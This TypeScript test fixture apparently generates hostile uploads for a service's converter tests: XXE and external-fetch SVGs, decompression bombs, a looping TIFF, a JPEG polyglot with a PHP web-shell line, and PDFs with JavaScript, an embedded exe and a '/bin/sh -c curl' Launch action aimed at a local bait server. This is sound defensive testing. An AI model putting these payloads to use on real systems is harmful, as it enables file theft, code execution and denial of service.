import { crc32, deflateSync } from 'node:zlib';
import type { FileFault, FileType } from '@rodnapamet/domain';
import sharp from 'sharp';
import { flagPage, pdfOf } from '../src/converters/pdf.ts';

/**
 * Files that somebody could send us to do harm, each made here in a few lines. None of them is in the repository as a
 * file. What they do is known for years, and none of it works on our programs: that is what hostile-files.test.ts tries.
 */

/** What a file could try to reach. Whoever gets there has won. */
export interface Bait {
  /** A server on this computer that counts who comes. Without "http://". */
  readonly server: string;
  /** Files of ours that lie outside of the folder: a picture all in green, a sound, and the drawing of a green page. */
  readonly picture: string;
  readonly sound: string;
  readonly drawing: string;
}

/** What comes of it: a fault, or copies. "#f00" is the colour of the whole picture, and "seconds" how long a sound is. */
export type Ending = FileFault | { readonly colour: string } | { readonly seconds: number };

export interface Hostile {
  readonly name: string;
  /** What the sender says that it is. */
  readonly announced: FileType;
  readonly bytes: Buffer;
  /** What we say of it before any program opens it. Nothing, if it looks as it should. */
  readonly seen?: FileFault;
  /** What our programs make of it, also if nobody had looked before. */
  readonly ending: Ending;
  /** For a PDF: what we say when we count its pages. Nothing, if it can be counted. */
  readonly counted?: FileFault;
}

const chunk = (name: string, data: Buffer): Buffer => {
  const body = Buffer.concat([Buffer.from(name), data]);
  const ends = Buffer.alloc(8);
  ends.writeUInt32BE(data.length, 0);
  ends.writeUInt32BE(crc32(body), 4);
  return Buffer.concat([ends.subarray(0, 4), body, ends.subarray(4)]);
};

/** A PNG that says how large it is, with other pieces before its picture. */
function png(width: number, height: number, rows: Buffer, ...before: readonly Buffer[]): Buffer {
  const head = Buffer.alloc(13);
  head.writeUInt32BE(width, 0);
  head.writeUInt32BE(height, 4);
  // One bit for each point, in grey.
  head.writeUInt8(1, 8);
  return Buffer.concat([
    Buffer.from('\x89PNG\r\n\x1a\n', 'latin1'),
    chunk('IHDR', head),
    ...before,
    chunk('IDAT', deflateSync(rows)),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

const picture = (colour: string) =>
  sharp({ create: { width: 200, height: 200, channels: 3, background: colour } });

/** A piece that the writer of a JPEG may fill as they like. */
function jpegPiece(kind: number, text: string): Buffer {
  const head = Buffer.from([0xff, kind, 0, 0]);
  head.writeUInt16BE(text.length + 2, 2);
  return Buffer.concat([head, Buffer.from(text)]);
}

/** A TIFF of one point whose list of pictures leads back to its first. */
function endlessTiff(): Buffer {
  const entries = [
    [256, 3, 1, 1],
    [257, 3, 1, 1],
    [258, 3, 1, 8],
    [259, 3, 1, 1],
    [262, 3, 1, 1],
    [273, 4, 1, 4],
    [278, 3, 1, 1],
    [279, 4, 1, 1],
  ] as const;
  const list = Buffer.alloc(2 + entries.length * 12 + 4);
  list.writeUInt16LE(entries.length, 0);
  for (const [place, [tag, type, count, value]] of entries.entries()) {
    const at = 2 + place * 12;
    list.writeUInt16LE(tag, at);
    list.writeUInt16LE(type, at + 2);
    list.writeUInt32LE(count, at + 4);
    list.writeUInt32LE(value, at + 8);
  }
  list.writeUInt32LE(8, list.length - 4);
  return Buffer.concat([Buffer.from([0x49, 0x49, 42, 0, 8, 0, 0, 0]), list]);
}

const script = ({ server }: Bait) => `<script src="http://${server}/script"></script>`;

/** A drawing in the language of web pages, which may name other files and other servers. */
const svg = ({ server, picture: file }: Bait, words = '', before = '') =>
  Buffer.from(
    `<?xml version="1.0"?>${before}` +
      '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200">' +
      `<style>@import url("http://${server}/style");</style><text y="20">${words}</text>` +
      `<image width="200" height="200" xlink:href="http://${server}/picture"/>` +
      `<image width="200" height="200" xlink:href="file://${file}"/></svg>`,
  );

async function pictures(bait: Bait): Promise<readonly Hostile[]> {
  const red = await picture('#f00').jpeg().toBuffer();
  const line = `${script(bait)}<?php system($_GET["c"]); ?>`;
  return [
    {
      name: 'a drawing that asks for other files, sent as a PNG',
      ...{ announced: 'image/png', bytes: svg(bait), seen: 'wrong_type', ending: 'broken' },
    },
    {
      name: 'a drawing with a word that stands for a whole file',
      announced: 'image/png',
      bytes: svg(bait, '&bait;', `<!DOCTYPE svg [<!ENTITY bait SYSTEM "file://${bait.drawing}">]>`),
      ...{ seen: 'wrong_type', ending: 'broken' },
    },
    {
      name: 'a PNG that says it has 90,000 points on each side',
      announced: 'image/png',
      bytes: png(90_000, 90_000, Buffer.alloc(1000)),
      ending: 'too_large',
    },
    {
      name: 'a PNG with a remark that becomes 200 MB',
      announced: 'image/png',
      bytes: png(
        ...([8, 8, Buffer.from('\0\xff'.repeat(8), 'latin1')] as const),
        chunk('zTXt', Buffer.concat([Buffer.from('Comment\0\0'), deflateSync(Buffer.alloc(2e8))])),
      ),
      ending: { colour: '#fff' },
    },
    {
      name: 'a PNG whose colours become 200 MB',
      announced: 'image/png',
      bytes: png(
        ...([8, 8, Buffer.from('\0\xff'.repeat(8), 'latin1')] as const),
        chunk('iCCP', Buffer.concat([Buffer.from('p3\0\0'), deflateSync(Buffer.alloc(2e8))])),
      ),
      ending: { colour: '#fff' },
    },
    {
      name: 'a TIFF whose pictures never end',
      ...{ announced: 'image/tiff', bytes: endlessTiff(), ending: { colour: '#000' } },
    },
    {
      name: 'a photograph with a program in its remark, and a web page and an archive behind it',
      announced: 'image/jpeg',
      bytes: Buffer.concat([
        ...[red.subarray(0, 2), jpegPiece(0xfe, line), jpegPiece(0xe1, `Exif\0\0${line}`)],
        ...[red.subarray(2), Buffer.from(`<html>${line}</html>`), Buffer.from('PK\x03\x04')],
      ]),
      ending: { colour: '#f00' },
    },
    {
      name: 'a web page that begins like a photograph',
      announced: 'image/jpeg',
      bytes: Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.from(line)]),
      ending: 'broken',
    },
  ];
}

/** A PDF of parts as they are written. The first is the catalogue, and the places do not have to be right. */
function partsOf(parts: readonly (string | Buffer)[]): Buffer {
  const pieces = [Buffer.from('%PDF-1.7\n')];
  const places: string[] = [];
  let length = pieces[0]?.length ?? 0;
  for (const [place, part] of parts.entries()) {
    places.push(`${String(length).padStart(10, '0')} 00000 n \n`);
    const piece = Buffer.concat([
      ...[Buffer.from(`${String(place + 1)} 0 obj`), Buffer.from(part), Buffer.from('endobj\n')],
    ]);
    pieces.push(piece);
    length += piece.length;
  }
  const size = String(parts.length + 1);
  const end =
    `xref\n0 ${size}\n0000000000 65535 f \n${places.join('')}` +
    `trailer<</Size ${size}/Root 1 0 R>>\nstartxref\n${String(length)}\n%%EOF\n`;
  return Buffer.concat([...pieces, Buffer.from(end)]);
}

const PAGES = '<</Type/Pages/Count 1/Kids[3 0 R]>>';
const page = (more: string, size = '0 0 200 200') =>
  `<</Type/Page/Parent 2 0 R/MediaBox[${size}]/Contents 4 0 R${more}>>`;
const stream = (drawing: string, more = '') =>
  `<<${more}/Length ${String(drawing.length)}>>stream\n${drawing}\nendstream`;
const RED = '1 0 0 rg 0 0 200 200 re f';

function books({ server, drawing, sound }: Bait): readonly Hostile[] {
  const squeezed = deflateSync(Buffer.from(`${RED}\n${' '.repeat(2e8)}`));
  const made = (name: string, bytes: Buffer, ending: Ending, counted?: FileFault): Hostile => ({
    ...{ name, announced: 'application/pdf', bytes, ending },
    ...(counted && { counted }),
  });
  return [
    made(
      'a PDF that starts programs, sends forms and holds a file',
      partsOf([
        '<</Type/Catalog/Pages 2 0 R/OpenAction 5 0 R/AA<</WC 6 0 R>>' +
          '/Names<</EmbeddedFiles<</Names[(a.exe) 7 0 R]>>/JavaScript<</Names[(a) 5 0 R]>>>>>>',
        PAGES,
        page(
          '/AA<</O 6 0 R>>/Annots[<</Type/Annot/Subtype/Link/Rect[0 0 200 200]/A 9 0 R>>' +
            '<</Type/Annot/Subtype/Screen/Rect[0 0 9 9]/A 10 0 R>>]',
        ),
        stream(RED),
        `<</S/JavaScript/JS(app.launchURL("http://${server}/js");this.submitForm("http://${server}/form"))>>`,
        `<</S/Launch/F(/bin/sh)/Unix<</F(/bin/sh)/P(-c "curl http://${server}/launch")>>>>`,
        '<</Type/Filespec/F(a.exe)/EF<</F 8 0 R>>>>',
        stream('MZ', '/Type/EmbeddedFile'),
        `<</S/URI/URI(http://${server}/uri)>>`,
        `<</S/GoToR/F(http://${server}/other.pdf)/D[0/Fit]>>`,
      ]),
      { colour: '#f00' },
    ),
    made(
      'a PDF whose page is in another file, and on another server',
      partsOf([
        '<</Type/Catalog/Pages 2 0 R>>',
        PAGES,
        '<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]/Contents[4 0 R 5 0 R 6 0 R]>>',
        stream(RED),
        `<</Length 0/F(${drawing})>>stream\n\nendstream`,
        `<</Length 0/F<</FS/URL/F(http://${server}/page)>>>>stream\n\nendstream`,
      ]),
      { colour: '#f00' },
    ),
    made(
      'a PDF whose pages are among their own pages',
      partsOf(['<</Type/Catalog/Pages 2 0 R>>', '<</Type/Pages/Count 1/Kids[2 0 R 2 0 R]>>']),
      { colour: '#fff' },
    ),
    made(
      'a PDF that says it has a thousand million pages',
      partsOf([
        '<</Type/Catalog/Pages 2 0 R>>',
        PAGES.replace('/Count 1', '/Count 1000000000'),
        page(''),
        stream(RED),
      ]),
      'broken',
      'broken',
    ),
    made(
      'a PDF with a picture that is drawn with itself',
      partsOf([
        '<</Type/Catalog/Pages 2 0 R>>',
        PAGES,
        page('/Resources<</XObject<</A 5 0 R>>>>'),
        stream(`${RED} /A Do`),
        stream('/A Do /A Do', '/Type/XObject/Subtype/Form/BBox[0 0 9 9]/Resources 6 0 R'),
        '<</XObject<</A 5 0 R>>>>',
      ]),
      { colour: '#f00' },
    ),
    made(
      'a PDF whose page becomes 200 MB',
      partsOf([
        '<</Type/Catalog/Pages 2 0 R>>',
        PAGES,
        page(''),
        Buffer.concat([
          Buffer.from(`<</Filter/FlateDecode/Length ${String(squeezed.length)}>>stream\n`),
          ...[squeezed, Buffer.from('\nendstream')],
        ]),
      ]),
      { colour: '#f00' },
    ),
    made(
      'a PDF with a page as large as a country',
      pdfOf([{ ...flagPage({ width: 1e9, height: 1e9 }, '1 0 0', '1 0 0') }]),
      { colour: '#f00' },
    ),
    {
      name: 'a list of other files, sent as a PDF',
      announced: 'application/pdf',
      bytes: Buffer.from(`ffconcat version 1.0\nfile '${sound}'\n`),
      ...{ seen: 'wrong_type', ending: 'broken', counted: 'broken' },
    },
    {
      name: 'a program, sent as a PDF',
      announced: 'application/pdf',
      bytes: Buffer.concat([Buffer.from('\x7fELF\x02\x01\x01'), Buffer.alloc(4096)]),
      ...{ seen: 'wrong_type', ending: 'broken', counted: 'broken' },
    },
  ];
}

const SAMPLES_A_SECOND = 8000;

/** One second of a sound in the simplest kind of file there is. "says": how long the file says that its sound is. */
export function wav(says?: number): Buffer {
  const head = Buffer.alloc(44);
  const size = SAMPLES_A_SECOND * 2;
  head.write('RIFF', 0);
  head.writeUInt32LE(says ?? 36 + size, 4);
  head.write('WAVEfmt ', 8);
  head.writeUInt32LE(16, 16);
  head.writeUInt16LE(1, 20);
  head.writeUInt16LE(1, 22);
  head.writeUInt32LE(SAMPLES_A_SECOND, 24);
  head.writeUInt32LE(size, 28);
  head.writeUInt16LE(2, 32);
  head.writeUInt16LE(16, 34);
  head.write('data', 36);
  head.writeUInt32LE(says ?? size, 40);
  const samples = Int16Array.from({ length: SAMPLES_A_SECOND }, (_, at) =>
    Math.round(Math.sin(at / 3) * 9000),
  );
  return Buffer.concat([head, Buffer.from(samples.buffer)]);
}

/** A box of an "mp4": its length, its name, and what is in it. */
const box = (name: string, ...parts: readonly Buffer[]): Buffer => {
  const body = Buffer.concat(parts);
  const head = Buffer.alloc(8);
  head.writeUInt32BE(body.length + 8, 0);
  head.write(name, 4, 'latin1');
  return Buffer.concat([head, body]);
};
const numbers = (size: 2 | 4, ...values: readonly number[]) => {
  const all = Buffer.alloc(size * values.length);
  for (const [place, value] of values.entries()) all.writeUIntBE(value, place * size, size);
  return all;
};

/** An "mp4" that says where its sound is: in another file of this computer. */
function soundElsewhere(file: string): Buffer {
  const name = Buffer.alloc(28);
  const ending = Buffer.alloc(64);
  const even = file.length % 2 === 1 ? `${file}\0` : file;
  const alias = Buffer.concat([
    ...[numbers(4, 0), Buffer.alloc(10), name, Buffer.alloc(12), ending, Buffer.alloc(16)],
    ...[numbers(2, 1, 1), Buffer.alloc(16), numbers(2, 2, file.length), Buffer.from(even)],
    numbers(2, 0xffff, 0),
  ]);
  const second = SAMPLES_A_SECOND;
  const entry = box(
    'sowt',
    ...[Buffer.alloc(6), numbers(2, 1), Buffer.alloc(8), numbers(2, 1, 16, 0, 0)],
    numbers(2, second, 0),
  );
  const table = box(
    'stbl',
    box('stsd', numbers(4, 0, 1), entry),
    box('stts', numbers(4, 0, 1, second, 1)),
    box('stsc', numbers(4, 0, 1, 1, second, 1)),
    box('stsz', numbers(4, 0, 2, second)),
    box('stco', numbers(4, 0, 1, 44)),
  );
  const media = box(
    'mdia',
    box('mdhd', numbers(4, 0, 0, 0, second, second, 0)),
    box('hdlr', numbers(4, 0, 0), Buffer.from('soun'), Buffer.alloc(13)),
    box(
      'minf',
      box('smhd', Buffer.alloc(8)),
      box('dinf', box('dref', numbers(4, 0, 1), box('alis', alias))),
      table,
    ),
  );
  const header = box('mvhd', numbers(4, 0, 0, 0, second, second), Buffer.alloc(80));
  const track = box(
    'trak',
    box('tkhd', numbers(4, 1, 0, 0, 1, 0, second), Buffer.alloc(60)),
    media,
  );
  return Buffer.concat([
    box('ftyp', Buffer.from('M4A \0\0\0\0M4A ')),
    box('moov', header, track),
    box('mdat', Buffer.alloc(64)),
  ]);
}

/** The cover of an album in front of a sound, with a picture that is far larger than it looks. */
function heavyCover(sound: Buffer): Buffer {
  const cover = png(60_000, 60_000, Buffer.alloc(60_000 * 7501));
  const about = Buffer.concat([Buffer.from('\0image/png\0\x03\0', 'latin1'), cover]);
  const frame = Buffer.concat([Buffer.from('APIC'), numbers(4, about.length), numbers(2, 0)]);
  const size = frame.length + about.length;
  // Seven bits in each of four bytes.
  const sizes = [21, 14, 7, 0].map((bits) => (size >> bits) & 0x7f);
  const head = Buffer.concat([Buffer.from('ID3\x03\0\0', 'latin1'), Buffer.from(sizes)]);
  return Buffer.concat([head, frame, about, sound]);
}

function recordings({ server, sound }: Bait, mp3: Buffer): readonly Hostile[] {
  const list = (name: string, announced: FileType, text: string): Hostile => ({
    ...{ name, announced, bytes: Buffer.from(text), seen: 'wrong_type', ending: 'broken' },
  });
  return [
    list(
      'a list of sounds on another server',
      'audio/mpeg',
      `#EXTM3U\n#EXT-X-TARGETDURATION:9\n#EXTINF:9,\nhttp://${server}/a.ts\n#EXT-X-ENDLIST\n`,
    ),
    list('a list of other files', 'audio/mp4', `ffconcat version 1.0\nfile '${sound}'\n`),
    list(
      'the words with which a telephone is called',
      'audio/wav',
      `v=0\no=- 0 0 IN IP4 127.0.0.1\ns=a\nc=IN IP4 127.0.0.1\nm=audio ${server.split(':')[1] ?? ''} RTP/AVP 0\n`,
    ),
    {
      name: 'a recording whose sound is in another file',
      ...{ announced: 'audio/mp4', bytes: soundElsewhere(sound), ending: 'broken' },
    },
    {
      name: 'a recording that says it has 4 GB',
      ...{ announced: 'audio/wav', bytes: wav(0xffff_fff0), ending: { seconds: 1 } },
    },
    {
      name: 'a recording with a cover of 60,000 points on each side',
      ...{ announced: 'audio/mpeg', bytes: heavyCover(mp3), ending: { seconds: 1 } },
    },
  ];
}

/** All of them. "mp3": a sound of one second. */
export const hostileFiles = async (bait: Bait, mp3: Buffer): Promise<readonly Hostile[]> => [
  ...(await pictures(bait)),
  ...books(bait),
  ...recordings(bait, mp3),
];
